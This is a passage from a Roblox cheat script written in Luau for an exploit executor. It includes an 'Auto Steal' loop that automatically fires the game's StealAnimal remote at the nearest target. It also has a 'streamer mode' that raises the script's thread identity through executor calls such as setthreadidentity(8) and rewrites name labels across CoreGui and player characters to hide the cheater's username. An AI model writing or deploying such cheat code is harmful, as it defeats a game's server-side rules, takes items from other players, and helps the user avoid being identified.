			if isStealing and Steal.Enabled then
				local fs = tick()
				local fd = math.max(Steal.Duration - stopTime, 0.05)
				while true do
					local fp = math.clamp((tick() - fs) / fd, 0, 1)
					setProg(stopAt + fp * (1 - stopAt))
					if fp >= 1 and not fired then
						fired = true
						pcall(function()
							for _, f in ipairs(data.trigger) do task.spawn(f) end
							local r = RepStorage:FindFirstChild("StealAnimal")
							if r and name then r:FireServer(name) end
							if prompt then prompt:Fire() end
						end)
						break
					end
					task.wait()
				end
			end

			setProg(0)
			data.ready = true
			isStealing = false
		end)
	end

	local function startSteal()
		if stealConn then return end
		stealConn = RS.Heartbeat:Connect(function()
			if not Steal.Enabled or isStealing then return end
			local root = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
			if not root then return end
			local p, n = findNearest()
			if p then doSteal(p, n) end
		end)
	end

	local function stopSteal()
		if stealConn then stealConn:Disconnect() stealConn = nil end
		isStealing = false
		setProg(0)
	end

	setAutoSteal = function(on)
		Steal.Enabled = on
		Engine.autoSteal = on and true or false
		gauge.Visible = on
		if on then startSteal() toast("ok", "✓", "Auto steal on", { key = "autosteal" })
		else stopSteal() toast("info", "~", "Auto steal off", { key = "autosteal" }) end
		saveSettings()
	end
end
autoStealToggle = switchRow(autoMationBox, 34, "Auto Steal", false, setAutoSteal)

----------------------------------------------------------------------
-- 25 · STREAMER MODE (OG name mask, FPS-fixed cadences)
----------------------------------------------------------------------

local streamerOn = false
local streamGradients = {}
local MASK_TEXT = "resselmy dns"

local frostTargets = { verContainer, autoContainer }
local frostPanels = {}
for i = 1, #frostTargets do
	local p = make("Frame", { Name = "Frost", BackgroundColor3 = L.ctrlHi, BackgroundTransparency = 0, Active = true, Visible = false, ZIndex = 40, Parent = card })
	corner(p, R_FIELD)
	grad(p, L.ctrlHi, L.ctrl, 115)
	frostPanels[i] = p
end

local maskedEntries = {}
local function elevateIdentity()
	if type(setthreadidentity) == "function" then pcall(setthreadidentity, 8) end
	if type(setidentity) == "function" then pcall(setidentity, 8) end
	if type(syn) == "table" and type(syn.set_thread_identity) == "function" then pcall(syn.set_thread_identity, 8) end
end
local function maskName(s, uname, disp)
	local out, i, n = {}, 1, #s
	local mlen = #MASK_TEXT
	while i <= n do
		if string.sub(s, i, i + mlen - 1) == MASK_TEXT then out[#out + 1] = MASK_TEXT i = i + mlen
		elseif uname ~= "" and string.sub(s, i, i + #uname - 1) == uname then out[#out + 1] = MASK_TEXT i = i + #uname
		elseif disp ~= "" and string.sub(s, i, i + #disp - 1) == disp then out[#out + 1] = MASK_TEXT i = i + #disp
		else out[#out + 1] = string.sub(s, i, i) i = i + 1 end
	end
	return table.concat(out)
end
-- scanCore=false skips CoreGui (its big tree); names there change rarely, so we
-- walk it only occasionally. PlayerGui + characters carry most live name labels.
local function maskRoots(scanCore)
	local roots = {}
	local okPg, pg = pcall(function() return LocalPlayer and LocalPlayer:FindFirstChildOfClass("PlayerGui") end)
	if okPg and pg then roots[#roots + 1] = pg end
	if scanCore then roots[#roots + 1] = CoreGuiService end
	local okPl, players = pcall(function() return Players:GetPlayers() end)
	if okPl and players then
		for _, plr in ipairs(players) do local char = plr.Character if char then roots[#roots + 1] = char end end
	end
	return roots
end
local function maskScan(scanCore)
	if not LocalPlayer then return end
	local uname = LocalPlayer.Name or ""
	if uname == "" then return end
	local okD, disp = pcall(function() return LocalPlayer.DisplayName end)
	disp = (okD and type(disp) == "string") and disp or ""
	for obj, entry in pairs(maskedEntries) do
		if not obj.Parent then
			if entry.grad then pcall(function() entry.grad:Destroy() end) end
			if entry.original ~= nil then pcall(function() obj.Text = entry.original end) end
			maskedEntries[obj] = nil
		end
	end
	for _, root in ipairs(maskRoots(scanCore)) do
		local okDesc, descs = pcall(function() return root:GetDescendants() end)
		if okDesc and descs then
			for _, obj in ipairs(descs) do
				local cls = obj.ClassName
				if cls == "TextLabel" or cls == "TextButton" or cls == "TextBox" then
					local okTxt, txt = pcall(function() return obj.Text end)
					if okTxt and type(txt) == "string" and txt ~= "" then
						local hit = string.find(txt, uname, 1, true) ~= nil or (disp ~= "" and string.find(txt, disp, 1, true) ~= nil)
						if hit then
							local entry = maskedEntries[obj]
							if not entry then entry = { original = txt } maskedEntries[obj] = entry end
							if txt ~= entry.applied then
								local new = maskName(txt, uname, disp)
								if new ~= txt then pcall(function() obj.Text = new end) end
								entry.applied = new
							end
							if not entry.grad then
								local g = Instance.new("UIGradient")
								g.Color = ColorSequence.new({ ColorSequenceKeypoint.new(0.00, L.black), ColorSequenceKeypoint.new(0.50, L.good), ColorSequenceKeypoint.new(1.00, L.black) })
								local okP = pcall(function() g.Parent = obj end)
								if okP and g.Parent then entry.grad = g streamGradients[#streamGradients + 1] = g else g:Destroy() end
							end
						end
					end
				end
			end
		end
	end
end
local function maskClear()
	for obj, entry in pairs(maskedEntries) do
		pcall(function()
			if entry.grad then entry.grad:Destroy() end
			if obj and obj.Parent and entry.original ~= nil then obj.Text = entry.original end
		end)
	end
	table.clear(maskedEntries) table.clear(streamGradients)
end
local function setStreamer(on)
	streamerOn = on Engine.streamer = on
	streamLabel.TextColor3 = on and L.accent or L.textDim
	strokeTo(streamBtnSt, on and L.info or L.hair, on and 0 or 0.4, "snappy")
	if on then elevateIdentity() pcall(maskScan, true)
	else for i = 1, #frostPanels do frostPanels[i].Visible = false end maskClear() end
	saveSettings()
end
streamBtn.MouseButton1Click:Connect(function() setStreamer(not streamerOn) end)

-- one elevated worker. The per-frame GetDescendants walk was the FPS sink; now
-- the full rescan runs at 1s (PlayerGui + characters) with CoreGui only every
-- ~3s, frost repositions at 10Hz, and the gradient sweep at ~30Hz only when
-- there is something to animate. Nothing runs while streamer mode is off.
task.spawn(function()
	elevateIdentity()
	local rescanAcc, coreAcc, frostAcc, gradAcc = 0, 0, 0, 0
	while true do
		local dt = RunService.Heartbeat:Wait()
		if not screenGui or not screenGui.Parent then break end
		if streamerOn then
			frostAcc += dt
			if frostAcc >= 0.1 then
				frostAcc = 0
				for i = 1, #frostTargets do
					local t, p = frostTargets[i], frostPanels[i]
					if (not minimized) and t and t.Parent then
						local s = uiScale.Scale if s <= 0 then s = 1 end
						local rel = (t.AbsolutePosition - card.AbsolutePosition) / s
						p.Position = UDim2.fromOffset(math.floor(rel.X) - 4, math.floor(rel.Y) - 4)
						p.Size = UDim2.fromOffset(math.floor(t.AbsoluteSize.X / s) + 8, math.floor(t.AbsoluteSize.Y / s) + 8)
						p.Visible = true
					else
						p.Visible = false
					end
				end
			end
			if #streamGradients > 0 then
				gradAcc += dt
				if gradAcc >= 0.03 then
					gradAcc = 0
					local off = os.clock() % 2 - 1
					for i = #streamGradients, 1, -1 do
						local g = streamGradients[i]
						if g and g.Parent then pcall(function() g.Offset = Vector2.new(off, 0) end) else table.remove(streamGradients, i) end
					end
				end
			end
			rescanAcc += dt coreAcc += dt
			if rescanAcc >= 1.0 then
				rescanAcc = 0
				local doCore = coreAcc >= 3.0
				if doCore then coreAcc = 0 end
				elevateIdentity()
				pcall(maskScan, doCore)
			end
		end
	end
end)

----------------------------------------------------------------------
-- 26 · boot
----------------------------------------------------------------------

local function refreshBoxes()
	powerBox.Text      = string.format("%g", Engine.customPower / 1000000)
	customBox.Text     = string.format("%g", Engine.custom)
	carryBox.Text      = string.format("%g", Engine.carryDelay)
	carryPowerBox.Text = string.format("%g", Engine.carryPower / 1000000)
end

local saved = loadSettings()
local startScale = nil
if saved then
	if type(saved.custom) == "number" and saved.custom > 0 then Engine.custom = math.clamp(saved.custom, DELAY_MIN, DELAY_MAX) end
	if type(saved.customPower) == "number" and saved.customPower > 0 then Engine.customPower = math.clamp(math.floor(saved.customPower), POWER_MIN, POWER_MAX) end
	if type(saved.carryDelay) == "number" and saved.carryDelay > 0 then Engine.carryDelay = math.clamp(saved.carryDelay, DELAY_MIN, DELAY_MAX) end
	if type(saved.carryPower) == "number" and saved.carryPower > 0 then Engine.carryPower = math.clamp(math.floor(saved.carryPower), POWER_MIN, POWER_MAX) end
	if type(saved.auto) == "boolean" then Engine.autoCarry = saved.auto end
	if type(saved.scale) == "number" then startScale = saved.scale end
	if type(saved.activate) == "string" then keybinds.activate = keyFromName(saved.activate, keybinds.activate) end
	if type(saved.streamer) == "boolean" then Engine.streamer = saved.streamer end
	if type(saved.cframeWalk) == "boolean" then Engine.cframeWalk = saved.cframeWalk end
	if type(saved.autoSteal) == "boolean" then Engine.autoSteal = saved.autoSteal end
	if type(saved.cardX) == "number" and type(saved.cardY) == "number" then cardOffset = Vector2.new(saved.cardX, saved.cardY) end
end

refreshBoxes()
if startScale == nil then
	startScale = (UserInputService.TouchEnabled and not UserInputService.MouseEnabled) and 1.0 or 0.85
end
card.Position = UDim2.new(0.5, cardOffset.X, 0.5, cardOffset.Y)

setScale(startScale)
applyActive() refreshKey() paintAuto() applyCarry()
autoSectionLabel.Visible = false
autoSectionLabel.Size = UDim2.new(1, 0, 0, 0)
autoContainer.Visible = false
autoContainer.Size = UDim2.new(1, 0, 0, 0)
syncHeight(false)
if walkToggle then walkToggle.set(Engine.cframeWalk, false) end
if Engine.autoSteal and autoStealToggle then autoStealToggle.set(true, false) setAutoSteal(true) end
paintToggles()
syncHeight(false)
if Engine.streamer then setStreamer(true) end

task.defer(function()
	RunService.Heartbeat:Wait()
	syncHeight(false)
	suppressSaveToast = false
end)